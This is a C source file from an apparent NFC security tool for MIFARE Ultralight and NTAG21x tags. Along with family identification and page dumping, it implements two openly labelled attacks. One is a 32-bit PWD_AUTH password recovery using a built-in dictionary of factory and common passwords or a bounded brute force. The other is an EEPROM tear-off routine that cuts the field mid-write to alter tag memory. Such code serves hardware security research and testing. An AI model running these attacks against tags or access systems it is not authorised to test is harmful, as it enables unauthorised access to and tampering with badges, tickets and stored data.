/*
 * NocSif — MIFARE Ultralight / NTAG21x parallel path (UL). See nfc_ul.h.
 *
 * Hardware-agnostic: all bus access + the tear primitive arrive through nocsif_ul_ops_t, supplied by
 * the ST25R3916 / RFAL worker (nfc.cpp). Pure stdint / string — host-buildable and unit-testable.
 *
 * Command set (ISO14443-3A Type-2, grounded against Proxmark3 `hf mfu` + NXP NTAG21x / MF0ULx1):
 *   READ        0x30 <page>                 -> 16 B (4 pages)
 *   WRITE       0xA2 <page> <4 B>           -> 4-bit ACK      (issued by the tear primitive in nfc.cpp)
 *   GET_VERSION 0x60                        -> 8 B            (EV1 / NTAG21x; plain UL NAKs + HALTs)
 *   PWD_AUTH    0x1B <pwd0..3>              -> 2 B PACK       (EV1 / NTAG21x; wrong password NAKs)
 */
#include "nfc_ul.h"

#include <string.h>
#include <stdio.h>

/* ---- family identification ------------------------------------------------------------------- */

bool nocsif_ul_sak_is_t2t(uint8_t sak)
{
    /* Type-2 (NTAG / Ultralight): SAK bit 3 (Classic) clear AND bit 5 (ISO-DEP / Type-4) clear. */
    return ((sak & 0x08u) == 0u) && ((sak & 0x20u) == 0u);
}

/* AUTH0 / PWD / PACK sit in the top config pages of the password-capable families. The layout is
 * uniform across NTAG213/215/216 and Ultralight-EV1 MF0UL11/21: CFG0 = last-3-pages-down, then CFG1,
 * PWD, PACK as the final page. (NTAG215: total 135 -> CFG0 0x83, CFG1 0x84, PWD 0x85, PACK 0x86.) */
static void set_pwd_pages(nocsif_ul_ident_t *id)
{
    if (id->total_pages >= 5) {
        id->cfg_page = (uint8_t)(id->total_pages - 4u);   /* CFG0 — AUTH0 lives in byte 3 */
        id->pwd_page = (uint8_t)(id->total_pages - 2u);   /* PWD  — 4 bytes, write-only   */
    }
}

int nocsif_ul_identify(const nocsif_ul_ops_t *ops, nocsif_ul_ident_t *ident)
{
    if (ops == NULL || ident == NULL) { return -1; }
    memset(ident, 0, sizeof *ident);

    uint8_t cmd = 0x60;   /* GET_VERSION */
    uint8_t v[16];
    uint16_t vl = 0;
    int rr = (ops->xcvr != NULL) ? ops->xcvr(ops->ctx, &cmd, 1, v, sizeof v, &vl) : -1;

    if (rr == 0 && vl >= 7 && v[1] == 0x04u) {            /* NXP answered GET_VERSION */
        memcpy(ident->version, v, 8);
        ident->version_len = (vl >= 8) ? 8 : (uint8_t)vl;
        uint8_t ptype = v[2], storage = v[6];
        if (ptype == 0x03u) {                             /* MIFARE Ultralight EV1 (MF0ULx1) */
            ident->kind = NOCSIF_UL_ULTRALIGHT_EV1;
            ident->supports_pwd = true;
            if (storage == 0x0Bu) {                       /* MF0UL11 — 48 B user, 20 pages */
                snprintf(ident->model, sizeof ident->model, "MIFARE Ultralight EV1 (MF0UL11)");
                ident->total_pages = 20; ident->user_pages = 12;
            } else if (storage == 0x0Eu) {                /* MF0UL21 — 128 B user, 41 pages */
                snprintf(ident->model, sizeof ident->model, "MIFARE Ultralight EV1 (MF0UL21)");
                ident->total_pages = 41; ident->user_pages = 32;
            } else {
                snprintf(ident->model, sizeof ident->model, "MIFARE Ultralight EV1");
                ident->total_pages = 20; ident->user_pages = 12;
            }
        } else if (ptype == 0x04u) {                      /* NTAG21x */
            ident->kind = NOCSIF_UL_NTAG21X;
            ident->supports_pwd = true;
            if (storage == 0x0Fu) {                       /* NTAG213 — 144 B, 45 pages */
                snprintf(ident->model, sizeof ident->model, "NTAG213");
                ident->total_pages = 45; ident->user_pages = 36;
            } else if (storage == 0x11u) {                /* NTAG215 — 504 B, 135 pages */
                snprintf(ident->model, sizeof ident->model, "NTAG215");
                ident->total_pages = 135; ident->user_pages = 126;
            } else if (storage == 0x13u) {                /* NTAG216 — 888 B, 231 pages */
                snprintf(ident->model, sizeof ident->model, "NTAG216");
                ident->total_pages = 231; ident->user_pages = 222;
            } else {
                snprintf(ident->model, sizeof ident->model, "NTAG (storage 0x%02X)", storage);
                ident->total_pages = 45; ident->user_pages = 36;
            }
        } else {
            ident->kind = NOCSIF_UL_NTAG_OTHER;
            snprintf(ident->model, sizeof ident->model, "NXP Type-2 (type 0x%02X)", ptype);
            ident->total_pages = 20; ident->user_pages = 12;
        }
        set_pwd_pages(ident);
    } else {
        /* No GET_VERSION: a plain MIFARE Ultralight (MF0ICU1) or an Ultralight-C (MF0ICU2, which uses
         * a 3DES AUTHENTICATE instead and is identified by nfc.cpp). Neither has a 32-bit PWD_AUTH. The
         * default-geometry plain-Ultralight dump still works over READ (0x30). */
        ident->kind = NOCSIF_UL_ULTRALIGHT;
        ident->supports_pwd = false;
        snprintf(ident->model, sizeof ident->model, "MIFARE Ultralight");
        ident->total_pages = 16; ident->user_pages = 12;
        /* GET_VERSION may have HALTed a plain Ultralight — restore it for whatever read follows. */
        if (ops->reselect != NULL) { (void)ops->reselect(ops->ctx); }
    }

    ident->user_bytes = (uint16_t)(ident->user_pages * 4u);
    return 0;
}

/* ---- full page dump -------------------------------------------------------------------------- */

size_t nocsif_ul_dump(const nocsif_ul_ops_t *ops, const nocsif_ul_ident_t *ident,
                      uint8_t *buf, size_t cap, uint16_t *pages_read)
{
    if (pages_read != NULL) { *pages_read = 0; }
    if (ops == NULL || ops->xcvr == NULL || buf == NULL || cap < 4u) { return 0; }

    uint16_t total = (ident != NULL && ident->total_pages > 0) ? ident->total_pages : 16u;
    size_t   pos   = 0;
    uint16_t pages = 0;

    for (uint16_t p = 0; p < total && pos + 4u <= cap; p += 4u) {
        uint8_t  cmd[2] = { 0x30u, (uint8_t)p };          /* READ returns 16 B = 4 pages */
        uint8_t  rx[16];
        uint16_t rl = 0;
        if (ops->xcvr(ops->ctx, cmd, 2, rx, sizeof rx, &rl) != 0 || rl < 4u) { break; }
        uint16_t n = (rl > 16u) ? 16u : rl;
        /* Keep only whole pages, and never past the tag's real end (a wrapped READ re-reads page 0). */
        if (n > (uint16_t)((total - p) * 4u)) { n = (uint16_t)((total - p) * 4u); }
        if (pos + n > cap) { n = (uint16_t)(cap - pos); }
        n = (uint16_t)(n & ~3u);
        if (n == 0u) { break; }
        memcpy(buf + pos, rx, n);
        pos   += n;
        pages  = (uint16_t)(pages + n / 4u);
    }
    if (pages_read != NULL) { *pages_read = pages; }
    return pos;
}

/* ---- attack (a): PWD_AUTH 32-bit password recovery ------------------------------------------- */

/* Built-in default-password list. Each entry is 4 bytes in transmit order (MSB first).
 *   - FF FF FF FF is the genuine NXP factory / transport default (confirmed in Flipper's
 *     mf_ultralight.c: "By default PWD is 0xFFFFFFFF ...", PACK 00 00). 00 00 00 00 is what a
 *     protected page reads back as (so it shows up on tags whose PWD was cleared).
 *   - The rest are COMMON operator / integrator guesses an owner may have set on their own tags —
 *     they are NOT vendor defaults. Neither Proxmark3 nor Flipper ships a static Ultralight password
 *     dictionary of these; the known real-world passwords (amiibo, some transit) are DERIVED from the
 *     UID at run time, not static, so they are out of scope for a static list. The operator's own
 *     dictionary file extends this starter set in a later increment. */
static const uint8_t s_pwd_dict[][4] = {
    { 0xFF, 0xFF, 0xFF, 0xFF },   /* NXP factory / transport default (PACK 00 00) — grounded */
    { 0x00, 0x00, 0x00, 0x00 },   /* protected-page read-back value                          */
    { 0x11, 0x11, 0x11, 0x11 },   /* --- common operator guesses below (not vendor defaults) */
    { 0x12, 0x34, 0x56, 0x78 },
    { 0x11, 0x22, 0x33, 0x44 },
    { 0xAA, 0xBB, 0xCC, 0xDD },
    { 0x1A, 0x2B, 0x3C, 0x4D },
    { 0x12, 0x12, 0x12, 0x12 },
    { 0x88, 0x88, 0x88, 0x88 },
    { 0x4E, 0x58, 0x50, 0x00 },   /* "NXP\0"  */
    { 0x50, 0x41, 0x43, 0x4B },   /* "PACK"   */
    { 0x30, 0x30, 0x30, 0x30 },   /* "0000"   */
};
#define UL_PWD_DICT_N  ((uint32_t)(sizeof s_pwd_dict / sizeof s_pwd_dict[0]))

uint32_t nocsif_ul_pwd_dict_count(void) { return UL_PWD_DICT_N; }

/* One PWD_AUTH attempt against the already-SELECTed tag. Returns 1 = accepted (pack filled), 0 = NAK
 * (wrong password), -1 = transceive error (card likely gone). */
static int ul_pwd_try(const nocsif_ul_ops_t *ops, const uint8_t pwd[4], uint8_t pack[2])
{
    uint8_t  tx[5] = { 0x1Bu, pwd[0], pwd[1], pwd[2], pwd[3] };
    uint8_t  rx[8];
    uint16_t rl = 0;
    int rr = ops->xcvr(ops->ctx, tx, sizeof tx, rx, sizeof rx, &rl);
    if (rr != 0) { return 0; }        /* a NAK surfaces as a non-zero transceive result = wrong PWD */
    if (rl < 2u) { return 0; }        /* a short / malformed answer is not an accept                */
    pack[0] = rx[0];
    pack[1] = rx[1];
    return 1;
}

int nocsif_ul_pwd_attack(const nocsif_ul_ops_t *ops, nocsif_ul_pwd_mode_t mode,
                         uint32_t brute_start, uint32_t brute_count,
                         int (*cancel)(void *), void *cancel_ctx,
                         nocsif_ul_pwd_result_t *out)
{
    if (ops == NULL || ops->xcvr == NULL || ops->reselect == NULL || out == NULL) { return -1; }
    memset(out, 0, sizeof *out);

    uint32_t budget = (mode == NOCSIF_UL_PWD_BRUTE)
                        ? (brute_count > NOCSIF_UL_BRUTE_MAX ? NOCSIF_UL_BRUTE_MAX : brute_count)
                        : UL_PWD_DICT_N;
    out->budget = budget;

    for (uint32_t i = 0; i < budget; i++) {
        if (cancel != NULL && cancel(cancel_ctx)) { out->aborted = true; break; }

        /* A wrong password NAKs and HALTs the card, so re-activate before every attempt. */
        if (ops->reselect(ops->ctx) != 0) {
            out->aborted = true;
            snprintf(out->msg, sizeof out->msg, "Tag left the field after %u tries.", (unsigned)out->tried);
            return 0;
        }

        uint8_t pwd[4];
        if (mode == NOCSIF_UL_PWD_BRUTE) {
            uint32_t w = brute_start + i;
            pwd[0] = (uint8_t)(w >> 24); pwd[1] = (uint8_t)(w >> 16);
            pwd[2] = (uint8_t)(w >> 8);  pwd[3] = (uint8_t)w;
        } else {
            memcpy(pwd, s_pwd_dict[i], 4);
        }

        uint8_t pack[2] = { 0, 0 };
        int r = ul_pwd_try(ops, pwd, pack);
        out->tried++;
        if (r == 1) {
            out->found = true;
            memcpy(out->pwd, pwd, 4);
            memcpy(out->pack, pack, 2);
            snprintf(out->msg, sizeof out->msg,
                     "Password %02X%02X%02X%02X accepted (PACK %02X%02X) after %u tries.",
                     pwd[0], pwd[1], pwd[2], pwd[3], pack[0], pack[1], (unsigned)out->tried);
            return 0;
        }
    }

    if (!out->found && !out->aborted) {
        snprintf(out->msg, sizeof out->msg, "No match in %u %s candidate(s).",
                 (unsigned)out->tried, mode == NOCSIF_UL_PWD_BRUTE ? "brute" : "dictionary");
    } else if (out->aborted) {
        snprintf(out->msg, sizeof out->msg, "Stopped after %u candidate(s).", (unsigned)out->tried);
    }
    return 0;
}

/* ---- attack (b): EEPROM tear-off (write-interrupt) ------------------------------------------- */

/* Read one 4-byte page (the first page of a READ's 16-byte answer). Returns 1 on success. */
static int ul_read_page(const nocsif_ul_ops_t *ops, uint8_t page, uint8_t out4[4])
{
    uint8_t  cmd[2] = { 0x30u, page };
    uint8_t  rx[16];
    uint16_t rl = 0;
    if (ops->xcvr(ops->ctx, cmd, 2, rx, sizeof rx, &rl) != 0 || rl < 4u) { return 0; }
    memcpy(out4, rx, 4);
    return 1;
}

int nocsif_ul_tearoff(const nocsif_ul_ops_t *ops, uint8_t page, const uint8_t wrdata[4],
                      uint32_t tear_us, uint32_t cycles,
                      int (*cancel)(void *), void *cancel_ctx,
                      nocsif_ul_tear_result_t *out)
{
    if (ops == NULL || ops->xcvr == NULL || ops->reselect == NULL ||
        ops->tear_write == NULL || out == NULL || wrdata == NULL) { return -1; }
    memset(out, 0, sizeof *out);
    out->page    = page;
    out->tear_us = tear_us;
    memcpy(out->wrdata, wrdata, 4);
    if (cycles == 0u) { cycles = 1u; }

    /* Read the target page before the first tear (so the operator sees what moved). */
    if (ops->reselect(ops->ctx) == 0 && ul_read_page(ops, page, out->before)) {
        out->before_valid = true;
    }

    uint32_t done = 0;
    for (uint32_t c = 0; c < cycles; c++) {
        if (cancel != NULL && cancel(cancel_ctx)) { break; }
        /* Bring the card up + SELECT it, then issue the WRITE and cut the field mid-program. */
        if (ops->reselect(ops->ctx) != 0) {
            snprintf(out->msg, sizeof out->msg, "Tag left the field after %u cycle(s).", (unsigned)done);
            out->cycles = done;
            return 0;
        }
        int acked = -1;
        (void)ops->tear_write(ops->ctx, page, wrdata, tear_us, &acked);
        done++;
    }
    out->cycles = done;

    /* Read the target page back after the tear cycles. */
    if (ops->reselect(ops->ctx) == 0 && ul_read_page(ops, page, out->after)) {
        out->after_valid = true;
    }

    if (out->before_valid && out->after_valid) {
        out->changed       = (memcmp(out->before, out->after, 4) != 0);
        out->matched_write = (memcmp(out->after, wrdata, 4) == 0);
        if (out->matched_write) {
            snprintf(out->msg, sizeof out->msg,
                     "Page %u fully written — tear %uus too late; shorten it.",
                     page, (unsigned)tear_us);
        } else if (out->changed) {
            snprintf(out->msg, sizeof out->msg,
                     "Page %u moved %02X%02X%02X%02X->%02X%02X%02X%02X at tear %uus.",
                     page, out->before[0], out->before[1], out->before[2], out->before[3],
                     out->after[0], out->after[1], out->after[2], out->after[3], (unsigned)tear_us);
        } else {
            snprintf(out->msg, sizeof out->msg,
                     "Page %u unchanged over %u cycle(s) at tear %uus; sweep the delay.",
                     page, (unsigned)done, (unsigned)tear_us);
        }
    } else {
        snprintf(out->msg, sizeof out->msg, "Tear ran %u cycle(s); page read-back unavailable.",
                 (unsigned)done);
    }
    return 0;
}
